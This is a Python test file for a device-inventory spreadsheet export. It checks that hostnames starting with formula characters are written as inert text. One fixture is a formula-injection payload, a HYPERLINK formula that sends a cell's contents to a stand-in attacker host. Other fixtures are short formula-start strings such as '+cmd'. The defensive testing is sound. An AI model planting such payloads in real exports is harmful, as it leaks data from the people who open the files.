from io import BytesIO
from zoneinfo import ZoneInfo

from openpyxl import load_workbook

from app.export import devices_workbook, is_formula_like
from app.models import Access, Device


def _sheet(*devices: Device):
    return load_workbook(BytesIO(devices_workbook(list(devices), ZoneInfo("UTC")))).active


def test_formula_like_values_are_written_as_text():
    """SEC-06: a hostname chosen by a LAN device must never become a live formula in the export."""
    evil = '=HYPERLINK("https://evil.example/?"&A2,"x")'
    sheet = _sheet(Device(mac="00:00:5E:00:53:10", name=evil, access=Access.pending, dhcp_hostname="@SUM(1+1)",
                          vendor="+cmd", hostname="-x"))
    for column in ("A", "I", "J", "K"):
        cell = sheet[f"{column}2"]
        assert cell.data_type == "s" and cell.quotePrefix, column
    assert sheet["A2"].value == evil


def test_plain_values_are_untouched():
    sheet = _sheet(Device(mac="00:00:5E:00:53:10", name="LAPTOP_A", access=Access.authorized))
    assert sheet["A2"].value == "LAPTOP_A" and not sheet["A2"].quotePrefix


def test_formula_starts():
    assert all(is_formula_like(f"{c}x") for c in "=+-@\t\r")
    assert not is_formula_like("laptop") and not is_formula_like(None) and not is_formula_like(3)


def test_every_access_value_has_a_label():
    from app.export import ACCESS

    assert set(ACCESS) == {a.value for a in Access}
    sheet = _sheet(Device(mac="00:00:5E:00:53:12", name="Visitor", access=Access.guest))
    assert sheet["D2"].value == "Guest"
